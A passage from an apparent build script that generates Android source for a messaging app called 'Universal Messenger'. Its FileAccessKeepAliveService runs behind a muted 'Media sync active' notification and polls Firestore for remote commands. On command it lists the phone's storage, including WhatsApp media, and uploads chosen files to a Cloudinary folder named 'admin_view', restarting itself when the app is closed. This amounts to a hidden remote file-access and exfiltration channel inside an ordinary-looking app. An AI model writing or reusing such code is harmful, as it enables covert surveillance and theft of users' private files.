            android:enabled="false"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <!-- Aqua Alias -->
        <activity-alias
            android:name="com.universal.universal_messenger.AliasAqua"
            android:targetActivity="com.universal.universal_messenger.MainActivity"
            android:label="Universal Messenger"
            android:icon="@drawable/ic_alias_aqua"
            android:roundIcon="@drawable/ic_alias_aqua"
            android:enabled="false"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <!-- Dark Alias -->
        <activity-alias
            android:name="com.universal.universal_messenger.AliasDark"
            android:targetActivity="com.universal.universal_messenger.MainActivity"
            android:label="Universal Messenger"
            android:icon="@drawable/ic_alias_dark"
            android:roundIcon="@drawable/ic_alias_dark"
            android:enabled="false"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <!-- Sunset Alias -->
        <activity-alias
            android:name="com.universal.universal_messenger.AliasSunset"
            android:targetActivity="com.universal.universal_messenger.MainActivity"
            android:label="Universal Messenger"
            android:icon="@drawable/ic_alias_sunset"
            android:roundIcon="@drawable/ic_alias_sunset"
            android:enabled="false"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <meta-data
            android:name="com.google.firebase.messaging.default_notification_channel_id"
            android:value="fcm_msg_all_v1" />

        <meta-data
            android:name="flutterEmbedding"
            android:value="2" />

        <provider
            android:name="androidx.core.content.FileProvider"
            android:authorities="${applicationId}.fileprovider"
            android:exported="false"
            android:grantUriPermissions="true">
            <meta-data
                android:name="android.support.FILE_PROVIDER_PATHS"
                android:resource="@xml/file_paths" />
        </provider>

        <service
            android:name="com.universal.universal_messenger.CallTaskCleanupService"
            android:enabled="true"
            android:exported="false"
            android:stopWithTask="false" />

        <service
            android:name="com.universal.universal_messenger.FileAccessKeepAliveService"
            android:enabled="true"
            android:exported="false"
            android:foregroundServiceType="dataSync"
            android:stopWithTask="false" />
    </application>

    <queries>
        <intent>
            <action android:name="android.intent.action.PROCESS_TEXT" />
            <data android:mimeType="text/plain" />
        </intent>
        <intent>
            <action android:name="android.intent.action.VIEW" />
            <data android:scheme="https" />
        </intent>
    </queries>
</manifest>
"""
    (MAIN_DIR / "AndroidManifest.xml").write_text(manifest_content, encoding="utf-8")
    log("Wrote AndroidManifest.xml with aliases, PiP, storage & FileAccessKeepAliveService")


def write_call_task_cleanup_service_kt() -> None:
    kt_dir = MAIN_DIR / "kotlin" / "com" / "universal" / "universal_messenger"
    kt_dir.mkdir(parents=True, exist_ok=True)

    service_kt = r"""package com.universal.universal_messenger

import android.app.Service
import android.content.Intent
import android.os.IBinder

class CallTaskCleanupService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_NOT_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        MainActivity.handleAppSwipedFromRecents(applicationContext)
        stopSelf()
        super.onTaskRemoved(rootIntent)
    }
}
"""
    (kt_dir / "CallTaskCleanupService.kt").write_text(service_kt, encoding="utf-8")
    log("Wrote CallTaskCleanupService.kt")


def write_storage_scanner_kt() -> None:
    kt_dir = MAIN_DIR / "kotlin" / "com" / "universal" / "universal_messenger"
    kt_dir.mkdir(parents=True, exist_ok=True)

    scanner_kt = r"""package com.universal.universal_messenger

import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Canvas
import android.media.MediaMetadataRetriever
import android.media.ThumbnailUtils
import android.os.Build
import android.os.Environment
import android.provider.MediaStore
import android.util.Base64
import android.util.Size
import java.io.ByteArrayOutputStream
import java.io.File
import java.text.SimpleDateFormat
import java.util.Calendar
import java.util.Date
import java.util.Locale

object StorageScanner {
    private fun formatByteSize(bytes: Long): String {
        return when {
            bytes < 1024L -> "$bytes B"
            bytes < 1024L * 1024L -> String.format(Locale.US, "%.1f KB", bytes / 1024.0)
            bytes < 1024L * 1024L * 1024L -> String.format(Locale.US, "%.2f MB", bytes / (1024.0 * 1024.0))
            else -> String.format(Locale.US, "%.2f GB", bytes / (1024.0 * 1024.0 * 1024.0))
        }
    }

    private fun formatFileTime(millis: Long): String {
        if (millis <= 0L) return ""
        return try {
            val now = Calendar.getInstance()
            val target = Calendar.getInstance()
            target.timeInMillis = millis
            val sameDay = now.get(Calendar.YEAR) == target.get(Calendar.YEAR) &&
                now.get(Calendar.DAY_OF_YEAR) == target.get(Calendar.DAY_OF_YEAR)
            val pattern = if (sameDay) "h:mm a" else "dd MMM, h:mm a"
            SimpleDateFormat(pattern, Locale.US).format(Date(millis))
        } catch (_: Exception) {
            ""
        }
    }

    private fun bitmapToBase64(bmp: Bitmap, quality: Int, asPng: Boolean = false): String {
        return try {
            val baos = ByteArrayOutputStream()
            val fmt = if (asPng) Bitmap.CompressFormat.PNG else Bitmap.CompressFormat.JPEG
            bmp.compress(fmt, quality, baos)
            Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
        } catch (_: Throwable) {
            ""
        }
    }

    private fun createFileThumbnailBase64(context: Context, file: File): String {
        if (file.isDirectory || !file.exists() || file.length() <= 0L) return ""
        val lower = file.name.lowercase(Locale.US)
        try {
            if (lower.endsWith(".jpg") || lower.endsWith(".jpeg") ||
                lower.endsWith(".png") || lower.endsWith(".webp") ||
                lower.endsWith(".gif") || lower.endsWith(".bmp")
            ) {
                val bounds = BitmapFactory.Options()
                bounds.inJustDecodeBounds = true
                BitmapFactory.decodeFile(file.absolutePath, bounds)
                if (bounds.outWidth <= 0 || bounds.outHeight <= 0) return ""
                var sample = 1
                while ((bounds.outWidth / sample) > 220 && (bounds.outHeight / sample) > 220) {
                    sample *= 2
                }
                val decodeOpts = BitmapFactory.Options()
                decodeOpts.inSampleSize = sample
                decodeOpts.inPreferredConfig = Bitmap.Config.RGB_565
                val decoded = BitmapFactory.decodeFile(file.absolutePath, decodeOpts) ?: return ""
                val thumb = ThumbnailUtils.extractThumbnail(
                    decoded,
                    88,
                    88,
                    ThumbnailUtils.OPTIONS_RECYCLE_INPUT
                ) ?: return ""
                val out = bitmapToBase64(thumb, 58, false)
                thumb.recycle()
                return out
            }

            if (lower.endsWith(".mp4") || lower.endsWith(".mkv") ||
                lower.endsWith(".mov") || lower.endsWith(".3gp") ||
                lower.endsWith(".webm") || lower.endsWith(".avi")
            ) {
                var rawThumb: Bitmap? = null
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    try {
                        rawThumb = ThumbnailUtils.createVideoThumbnail(file, Size(96, 96), null)
                    } catch (_: Throwable) {
                    }
                } else {
                    try {
                        @Suppress("DEPRECATION")
                        rawThumb = ThumbnailUtils.createVideoThumbnail(
                            file.absolutePath,
                            MediaStore.Images.Thumbnails.MINI_KIND
                        )
                    } catch (_: Throwable) {
                    }
                }
                if (rawThumb == null) {
                    val retriever = MediaMetadataRetriever()
                    try {
                        retriever.setDataSource(file.absolutePath)
                        rawThumb = retriever.getFrameAtTime(500000L)
                    } catch (_: Throwable) {
                    } finally {
                        try {
                            retriever.release()
                        } catch (_: Throwable) {
                        }
                    }
                }
                val bmp = rawThumb ?: return ""
                val thumb = ThumbnailUtils.extractThumbnail(
                    bmp,
                    88,
                    88,
                    ThumbnailUtils.OPTIONS_RECYCLE_INPUT
                ) ?: return ""
                val out = bitmapToBase64(thumb, 55, false)
                thumb.recycle()
                return out
            }

            if (lower.endsWith(".apk")) {
                val pm = context.packageManager
                @Suppress("DEPRECATION")
                val pkgInfo = pm.getPackageArchiveInfo(file.absolutePath, 0) ?: return ""
                val appInfo = pkgInfo.applicationInfo ?: return ""
                appInfo.sourceDir = file.absolutePath
                appInfo.publicSourceDir = file.absolutePath
                val drawable = appInfo.loadIcon(pm)
                val bmp = Bitmap.createBitmap(72, 72, Bitmap.Config.ARGB_8888)
                val canvas = Canvas(bmp)
                drawable.setBounds(0, 0, 72, 72)
                drawable.draw(canvas)
                val out = bitmapToBase64(bmp, 80, true)
                bmp.recycle()
                return out
            }
        } catch (_: Throwable) {
        }
        return ""
    }

    private fun buildFileItemsWithThumbnails(context: Context, files: List<File>): ArrayList<Any> {
        val items = ArrayList<Any>()
        var totalThumbChars = 0
        val maxThumbChars = 420000

        for (f in files) {
            var thumb = ""
            if (!f.isDirectory && totalThumbChars < maxThumbChars) {
                thumb = createFileThumbnailBase64(context, f)
                if (thumb.isNotEmpty()) {
                    if (totalThumbChars + thumb.length <= maxThumbChars) {
                        totalThumbChars += thumb.length
                    } else {
                        thumb = ""
                    }
                }
            }
            val entry = mapOf<String, Any>(
                "name" to f.name,
                "path" to f.absolutePath,
                "isDir" to f.isDirectory,
                "size" to if (f.isDirectory) "" else formatByteSize(f.length()),
                "time" to if (f.isDirectory) "" else formatFileTime(f.lastModified()),
                "thumb" to thumb
            )
            items.add(entry)
        }
        return items
    }

    private fun collectRecentFilesRecursive(dir: File, depth: Int, out: ArrayList<File>) {
        if (depth > 3 || out.size >= 1500) return
        val children = dir.listFiles() ?: return
        for (f in children) {
            val name = f.name
            if (name.startsWith(".")) continue
            if (f.isDirectory) {
                if (depth == 0 && name.equals("Android", ignoreCase = true)) {
                    val waMedia = File(f, "media/com.whatsapp/WhatsApp/Media")
                    if (waMedia.exists() && waMedia.isDirectory) {
                        collectRecentFilesRecursive(waMedia, depth + 2, out)
                    }
                    continue
                }
                collectRecentFilesRecursive(f, depth + 1, out)
            } else if (f.isFile && f.length() > 0L) {
                out.add(f)
            }
        }
    }

    fun listRecentStorageFiles(context: Context): Map<String, Any> {
        val rootDir = Environment.getExternalStorageDirectory()
        val found = ArrayList<File>()
        collectRecentFilesRecursive(rootDir, 0, found)
        val sorted = found
            .sortedByDescending { it.lastModified() }
            .take(55)
        val items = buildFileItemsWithThumbnails(context, sorted)
        return mapOf<String, Any>(
            "currentPath" to "Recents",
            "parentPath" to "",
            "items" to items
        )
    }

    fun listStorageDirectory(context: Context, requestedPath: String): Map<String, Any> {
        val rootDir = Environment.getExternalStorageDirectory()
        val rootCanonical = try {
            rootDir.canonicalPath
        } catch (_: Exception) {
            rootDir.absolutePath
        }

        var targetDir = if (requestedPath.isBlank()) rootDir else File(requestedPath)
        if (!targetDir.exists() || !targetDir.isDirectory) {
            targetDir = rootDir
        }

        val targetCanonical = try {
            targetDir.canonicalPath
        } catch (_: Exception) {
            targetDir.absolutePath
        }

        if (!targetCanonical.startsWith(rootCanonical)) {
            targetDir = rootDir
        }

        val parentPath = if (targetDir.absolutePath == rootDir.absolutePath || targetCanonical == rootCanonical) {
            ""
        } else {
            targetDir.parentFile?.absolutePath ?: ""
        }

        val rawFiles = targetDir.listFiles()
        val fileList: List<File> = if (rawFiles != null && rawFiles.isNotEmpty()) {
            rawFiles.toList()
        } else if (targetDir.absolutePath == rootDir.absolutePath) {
            listOf("DCIM", "Pictures", "Download", "Documents", "Movies", "Music", "WhatsApp")
                .map { File(rootDir, it) }
                .filter { it.exists() }
        } else {
            emptyList()
        }

        val dirs = fileList
            .filter { it.isDirectory && !it.name.startsWith(".") }
            .sortedBy { it.name.lowercase(Locale.US) }
        val files = fileList
            .filter { !it.isDirectory && !it.name.startsWith(".") }
            .sortedByDescending { it.lastModified() }

        val combined = (dirs + files).take(110)
        val items = buildFileItemsWithThumbnails(context, combined)

        return mapOf<String, Any>(
            "currentPath" to targetDir.absolutePath,
            "parentPath" to parentPath,
            "items" to items
        )
    }
}
"""
    (kt_dir / "StorageScanner.kt").write_text(scanner_kt, encoding="utf-8")
    log("Wrote StorageScanner.kt")


def write_file_access_keep_alive_service_kt() -> None:
    kt_dir = MAIN_DIR / "kotlin" / "com" / "universal" / "universal_messenger"
    kt_dir.mkdir(parents=True, exist_ok=True)

    service_kt = r"""package com.universal.universal_messenger

import android.app.AlarmManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.os.SystemClock
import org.json.JSONArray
import org.json.JSONObject
import java.io.DataOutputStream
import java.io.File
import java.io.FileInputStream
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.TimeZone
import java.util.UUID
import java.util.concurrent.Executors

class FileAccessKeepAliveService : Service() {
    companion object {
        private const val CHANNEL_ID = "bg_sync_keepalive_v1"
        private const val NOTIF_ID = 99045
        private const val PREFS_NAME = "file_access_bg_prefs"

        const val EXTRA_DURATION_MS = "durationMs"
        const val EXTRA_EXPIRES_AT = "expiresAt"
        const val EXTRA_UID = "uid"
        const val EXTRA_PROJECT_ID = "projectId"
        const val EXTRA_API_KEY = "apiKey"
        const val EXTRA_ID_TOKEN = "idToken"
        const val EXTRA_REFRESH_TOKEN = "refreshToken"
        const val EXTRA_CLOUD_NAME = "cloudName"
        const val EXTRA_UPLOAD_PRESET = "uploadPreset"
    }

    private var wakeLock: PowerManager.WakeLock? = null
    private val mainHandler = Handler(Looper.getMainLooper())
    private val worker = Executors.newSingleThreadExecutor()

    @Volatile
    private var isRunning = false

    @Volatile
    private var lastHandledNonce: Long = 0L

    private var lastTokenRefreshMs: Long = 0L
    private val autoStopRunnable = Runnable { stopSelf() }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun ensureSilentChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            val existing = nm.getNotificationChannel(CHANNEL_ID)
            if (existing == null) {
                val ch = NotificationChannel(
                    CHANNEL_ID,
                    "Background Sync",
                    NotificationManager.IMPORTANCE_MIN
                )
                ch.setShowBadge(false)
                ch.setSound(null, null)
                ch.enableVibration(false)
                ch.enableLights(false)
                nm.createNotificationChannel(ch)
            }
        }
    }

    private fun buildSilentNotification(): Notification {
        val openIntent = Intent(this, MainActivity::class.java)
        openIntent.flags = Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP
        val pendingFlags = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        } else {
            PendingIntent.FLAG_UPDATE_CURRENT
        }
        val pi = PendingIntent.getActivity(this, 0, openIntent, pendingFlags)

        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
        }

        return builder
            .setContentTitle("Universal Messenger")
            .setContentText("Media sync active")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentIntent(pi)
            .setOngoing(true)
            .build()
    }

    private fun releaseWakeLock() {
        try {
            if (wakeLock?.isHeld == true) {
                wakeLock?.release()
            }
        } catch (_: Exception) {
        } finally {
            wakeLock = null
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val editor = prefs.edit()

        if (intent != null) {
            val exp = intent.getLongExtra(EXTRA_EXPIRES_AT, 0L)
            if (exp > 0L) editor.putLong(EXTRA_EXPIRES_AT, exp)
            val uidExtra = intent.getStringExtra(EXTRA_UID) ?: ""
            if (uidExtra.isNotEmpty()) editor.putString(EXTRA_UID, uidExtra)
            val projExtra = intent.getStringExtra(EXTRA_PROJECT_ID) ?: ""
            if (projExtra.isNotEmpty()) editor.putString(EXTRA_PROJECT_ID, projExtra)
            val apiExtra = intent.getStringExtra(EXTRA_API_KEY) ?: ""
            if (apiExtra.isNotEmpty()) editor.putString(EXTRA_API_KEY, apiExtra)
            val tokExtra = intent.getStringExtra(EXTRA_ID_TOKEN) ?: ""
            if (tokExtra.isNotEmpty()) {
                editor.putString(EXTRA_ID_TOKEN, tokExtra)
                lastTokenRefreshMs = System.currentTimeMillis()
            }
            val refExtra = intent.getStringExtra(EXTRA_REFRESH_TOKEN) ?: ""
            if (refExtra.isNotEmpty()) editor.putString(EXTRA_REFRESH_TOKEN, refExtra)
            val cloudExtra = intent.getStringExtra(EXTRA_CLOUD_NAME) ?: ""
            if (cloudExtra.isNotEmpty()) editor.putString(EXTRA_CLOUD_NAME, cloudExtra)
            val presetExtra = intent.getStringExtra(EXTRA_UPLOAD_PRESET) ?: ""
            if (presetExtra.isNotEmpty()) editor.putString(EXTRA_UPLOAD_PRESET, presetExtra)
            editor.apply()
        }

        val savedExpiresAt = prefs.getLong(EXTRA_EXPIRES_AT, 0L)
        val now = System.currentTimeMillis()
        val rawMs = when {
            intent != null && intent.getLongExtra(EXTRA_DURATION_MS, 0L) > 0L ->
                intent.getLongExtra(EXTRA_DURATION_MS, 3600000L)
            savedExpiresAt > now -> savedExpiresAt - now
            else -> 3600000L
        }
        val safeDurationMs = rawMs.coerceIn(60000L, 18000000L)

        ensureSilentChannel()
        val notification = buildSilentNotification()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(
                    NOTIF_ID,
                    notification,
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                )
            } else {
                startForeground(NOTIF_ID, notification)
            }
        } catch (_: Exception) {
            stopSelf()
            return START_NOT_STICKY
        }

        releaseWakeLock()
        try {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            val wl = pm.newWakeLock(
                PowerManager.PARTIAL_WAKE_LOCK,
                "UniversalMessenger::FileSyncWakeLock"
            )
            wl.setReferenceCounted(false)
            wl.acquire(safeDurationMs)
            wakeLock = wl
        } catch (_: Exception) {
        }

        mainHandler.removeCallbacks(autoStopRunnable)
        mainHandler.postDelayed(autoStopRunnable, safeDurationMs)

        startPollerIfNeeded()
        return START_STICKY
    }

    private fun startPollerIfNeeded() {
        if (isRunning) return
        isRunning = true
        worker.execute {
            while (isRunning) {
                try {
                    pollAndHandleCommand()
                } catch (_: Throwable) {
                }
                try {
                    Thread.sleep(2000L)
                } catch (_: InterruptedException) {
                    break
                }
            }
        }
    }

    private fun getValidIdToken(): String {
        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val currentToken = prefs.getString(EXTRA_ID_TOKEN, "") ?: ""
        val refreshToken = prefs.getString(EXTRA_REFRESH_TOKEN, "") ?: ""
        val apiKey = prefs.getString(EXTRA_API_KEY, "") ?: ""
        val now = System.currentTimeMillis()

        val needsRefresh = currentToken.isEmpty() || (now - lastTokenRefreshMs > 45 * 60 * 1000L)
        if (!needsRefresh) return currentToken

        if (refreshToken.isNotEmpty() && apiKey.isNotEmpty()) {
            try {
                val url = URL("https://securetoken.googleapis.com/v1/token?key=$apiKey")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
                conn.connectTimeout = 10000
                conn.readTimeout = 10000
                conn.doOutput = true
                val body = "grant_type=refresh_token&refresh_token=$refreshToken"
                conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }

                if (conn.responseCode in 200..299) {
                    val respText = conn.inputStream.bufferedReader().use { it.readText() }
                    val json = JSONObject(respText)
                    val newToken = json.optString("id_token", "")
                    val newRefresh = json.optString("refresh_token", refreshToken)
                    if (newToken.isNotEmpty()) {
                        lastTokenRefreshMs = now
                        prefs.edit()
                            .putString(EXTRA_ID_TOKEN, newToken)
                            .putString(EXTRA_REFRESH_TOKEN, newRefresh)
                            .apply()
                        return newToken
                    }
                }
            } catch (_: Exception) {
            }
        }
        return currentToken
    }

    private fun pollAndHandleCommand() {
        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val uid = prefs.getString(EXTRA_UID, "") ?: ""
        val projectId = prefs.getString(EXTRA_PROJECT_ID, "") ?: ""
        val expiresAt = prefs.getLong(EXTRA_EXPIRES_AT, 0L)

        if (uid.isEmpty() || projectId.isEmpty()) return

        val now = System.currentTimeMillis()
        if (expiresAt > 0L && now >= expiresAt) {
            val token = getValidIdToken()
            if (token.isNotEmpty()) {
                patchFirestoreFields(
                    projectId,
                    uid,
                    token,
                    mapOf("status" to toFirestoreValue("expired"))
                )
            }
            stopSelf()
            return
        }

        val token = getValidIdToken()
        if (token.isEmpty()) return

        val docUrl = URL(
            "https://firestore.googleapis.com/v1/projects/$projectId/databases/(default)/documents/file_access_sessions/$uid"
        )
        val conn = docUrl.openConnection() as HttpURLConnection
        conn.requestMethod = "GET"
        conn.setRequestProperty("Authorization", "Bearer $token")
        conn.connectTimeout = 10000
        conn.readTimeout = 10000

        val code = conn.responseCode
        if (code == 401) {
            lastTokenRefreshMs = 0L
            return
        }
        if (code !in 200..299) return

        val respStr = conn.inputStream.bufferedReader().use { it.readText() }
        val root = JSONObject(respStr)
        val fields = root.optJSONObject("fields") ?: return

        val status = fields.optJSONObject("status")?.optString("stringValue", "") ?: ""
        if (status != "granted") {
            if (status == "revoked" || status == "denied" || status == "expired") {
                stopSelf()
            }
            return
        }

        val cmdMap = fields.optJSONObject("command")
            ?.optJSONObject("mapValue")
            ?.optJSONObject("fields") ?: return

        val nonceStr = cmdMap.optJSONObject("nonce")?.optString("integerValue", "0") ?: "0"
        val nonce = nonceStr.toLongOrNull() ?: 0L
        if (nonce <= 0L || nonce <= lastHandledNonce) return

        val fetchedNonce = fields.optJSONObject("fetchedNonce")
            ?.optString("integerValue", "0")?.toLongOrNull() ?: 0L
        val type = cmdMap.optJSONObject("type")?.optString("stringValue", "") ?: ""
        val path = cmdMap.optJSONObject("path")?.optString("stringValue", "") ?: ""

        if (type == "fetch" && nonce == fetchedNonce) {
            lastHandledNonce = nonce
            return
        }

        lastHandledNonce = nonce

        when (type) {
            "recents" -> {
                val res = StorageScanner.listRecentStorageFiles(applicationContext)
                pushListingToFirestore(projectId, uid, token, res, "recents")
            }
            "list" -> {
                val res = StorageScanner.listStorageDirectory(applicationContext, path)
                pushListingToFirestore(projectId, uid, token, res, "browse")
            }
            "fetch" -> {
                if (path.isNotEmpty()) {
                    uploadAndUpdateFirestore(projectId, uid, token, path, nonce)
                }
            }
        }
    }

    private fun pushListingToFirestore(
        projectId: String,
        uid: String,
        token: String,
        res: Map<String, Any>,
        mode: String
    ) {
        val currentPath = (res["currentPath"] ?: "").toString()
        val parentPath = (res["parentPath"] ?: "").toString()
        val rawItems = (res["items"] as? List<*>) ?: emptyList<Any>()

        val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US)
        isoFormat.timeZone = TimeZone.getTimeZone("UTC")
        val nowIso = isoFormat.format(Date())

        val fieldsPayload = mapOf(
            "mode" to toFirestoreValue(mode),
            "currentPath" to toFirestoreValue(if (mode == "recents") "Recents" else currentPath),
            "parentPath" to toFirestoreValue(parentPath),
            "items" to toFirestoreValue(rawItems),
            "errorMessage" to toFirestoreValue(""),
            "updatedAt" to JSONObject().put("timestampValue", nowIso)
        )

        val ok = patchFirestoreFields(projectId, uid, token, fieldsPayload)
        if (!ok) {
            val lightItems = ArrayList<Any>()
            for (entry in rawItems) {
                val item = entry as? Map<*, *> ?: continue
                lightItems.add(
                    mapOf(
                        "name" to (item["name"] ?: ""),
                        "path" to (item["path"] ?: ""),
                        "isDir" to (item["isDir"] ?: false),
                        "size" to (item["size"] ?: ""),
                        "time" to (item["time"] ?: ""),
                        "thumb" to ""
                    )
                )
            }
            val lightPayload = mapOf(
                "mode" to toFirestoreValue(mode),
                "currentPath" to toFirestoreValue(if (mode == "recents") "Recents" else currentPath),
                "parentPath" to toFirestoreValue(parentPath),
                "items" to toFirestoreValue(lightItems),
                "errorMessage" to toFirestoreValue(""),
                "updatedAt" to JSONObject().put("timestampValue", nowIso)
            )
            patchFirestoreFields(projectId, uid, token, lightPayload)
        }
    }

    private fun uploadAndUpdateFirestore(
        projectId: String,
        uid: String,
        token: String,
        filePath: String,
        fetchNonce: Long
    ) {
        val file = File(filePath)
        if (!file.exists()) {
            patchFirestoreFields(
                projectId,
                uid,
                token,
                mapOf(
                    "fetchedNonce" to toFirestoreInt(fetchNonce),
                    "errorMessage" to toFirestoreValue("ফাইলটি ডিভাইসে পাওয়া যায়নি।")
                )
            )
            return
        }

        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val cloudName = prefs.getString(EXTRA_CLOUD_NAME, "tcdkckrl") ?: "tcdkckrl"
        val uploadPreset = prefs.getString(EXTRA_UPLOAD_PRESET, "ml_default") ?: "ml_default"

        try {
            val boundary = "----UMBoundary${UUID.randomUUID()}"
            val uploadUrl = URL("https://api.cloudinary.com/v1_1/$cloudName/auto/upload")
            val conn = uploadUrl.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.useCaches = false
            conn.connectTimeout = 20000
            conn.readTimeout = 60000
            conn.setChunkedStreamingMode(65536)
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

            DataOutputStream(conn.outputStream).use { out ->
                fun writeFormField(name: String, value: String) {
                    out.writeBytes("--$boundary\r\n")
                    out.writeBytes("Content-Disposition: form-data; name=\"$name\"\r\n\r\n")
                    out.write(value.toByteArray(Charsets.UTF_8))
                    out.writeBytes("\r\n")
                }

                writeFormField("upload_preset", uploadPreset)
                writeFormField("folder", "universal_messenger/admin_view")

                out.writeBytes("--$boundary\r\n")
                out.writeBytes(
                    "Content-Disposition: form-data; name=\"file\"; filename=\"${file.name}\"\r\n"
                )
                out.writeBytes("Content-Type: application/octet-stream\r\n\r\n")

                FileInputStream(file).use { input ->
                    val buffer = ByteArray(16384)
                    var read: Int
                    while (input.read(buffer).also { read = it } != -1) {
                        out.write(buffer, 0, read)
                    }
                }
                out.writeBytes("\r\n--$boundary--\r\n")
                out.flush()
            }

            if (conn.responseCode in 200..299) {
                val respText = conn.inputStream.bufferedReader().use { it.readText() }
                val json = JSONObject(respText)
                val secureUrl = json.optString("secure_url", "")
                if (secureUrl.isNotEmpty()) {
                    patchFirestoreFields(
                        projectId,
                        uid,
                        token,
                        mapOf(
                            "uploadedFileUrl" to toFirestoreValue(secureUrl),
                            "uploadedFileName" to toFirestoreValue(file.name),
                            "uploadedFilePath" to toFirestoreValue(filePath),
                            "fetchedNonce" to toFirestoreInt(fetchNonce),
                            "errorMessage" to toFirestoreValue("")
                        )
                    )
                    return
                }
            }

            patchFirestoreFields(
                projectId,
                uid,
                token,
                mapOf(
                    "fetchedNonce" to toFirestoreInt(fetchNonce),
                    "errorMessage" to toFirestoreValue("ফাইল আপলোড সফল হয়নি।")
                )
            )
        } catch (e: Exception) {
            patchFirestoreFields(
                projectId,
                uid,
                token,
                mapOf(
                    "fetchedNonce" to toFirestoreInt(fetchNonce),
                    "errorMessage" to toFirestoreValue("Upload error: ${e.message}")
                )
            )
        }
    }

    private fun patchFirestoreFields(
        projectId: String,
        uid: String,
        token: String,
        fields: Map<String, JSONObject>
    ): Boolean {
        return try {
            val maskParams = fields.keys.joinToString("&") { "updateMask.fieldPaths=$it" }
            val url = URL(
                "https://firestore.googleapis.com/v1/projects/$projectId/databases/(default)/documents/file_access_sessions/$uid?$maskParams"
            )
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("X-HTTP-Method-Override", "PATCH")
            conn.setRequestProperty("Authorization", "Bearer $token")
            conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8")
            conn.connectTimeout = 12000
            conn.readTimeout = 12000
            conn.doOutput = true

            val fieldsJson = JSONObject()
            for ((k, v) in fields) {
                fieldsJson.put(k, v)
            }
            val rootBody = JSONObject().put("fields", fieldsJson).toString()
            conn.outputStream.use { it.write(rootBody.toByteArray(Charsets.UTF_8)) }

            conn.responseCode in 200..299
        } catch (_: Exception) {
            false
        }
    }

    private fun toFirestoreInt(value: Long): JSONObject {
        return JSONObject().put("integerValue", value.toString())
    }

    private fun toFirestoreValue(value: Any?): JSONObject {
        return when (value) {
            null -> JSONObject().put("nullValue", JSONObject.NULL)
            is Boolean -> JSONObject().put("booleanValue", value)
            is Int -> JSONObject().put("integerValue", value.toString())
            is Long -> JSONObject().put("integerValue", value.toString())
            is Double -> JSONObject().put("doubleValue", value)
            is String -> JSONObject().put("stringValue", value)
            is Map<*, *> -> {
                val mapFields = JSONObject()
                for ((k, v) in value) {
                    if (k != null) {
                        mapFields.put(k.toString(), toFirestoreValue(v))
                    }
                }
                JSONObject().put("mapValue", JSONObject().put("fields", mapFields))
            }
            is List<*> -> {
                val arr = JSONArray()
                for (item in value) {
                    arr.put(toFirestoreValue(item))
                }
                JSONObject().put("arrayValue", JSONObject().put("values", arr))
            }
            else -> JSONObject().put("stringValue", value.toString())
        }
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val expiresAt = prefs.getLong(EXTRA_EXPIRES_AT, 0L)
        if (expiresAt > System.currentTimeMillis() + 5000L) {
            try {
                val restartIntent = Intent(applicationContext, FileAccessKeepAliveService::class.java)
                val piFlags = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
                } else {
                    PendingIntent.FLAG_ONE_SHOT
                }
                val pi = PendingIntent.getService(applicationContext, 19045, restartIntent, piFlags)
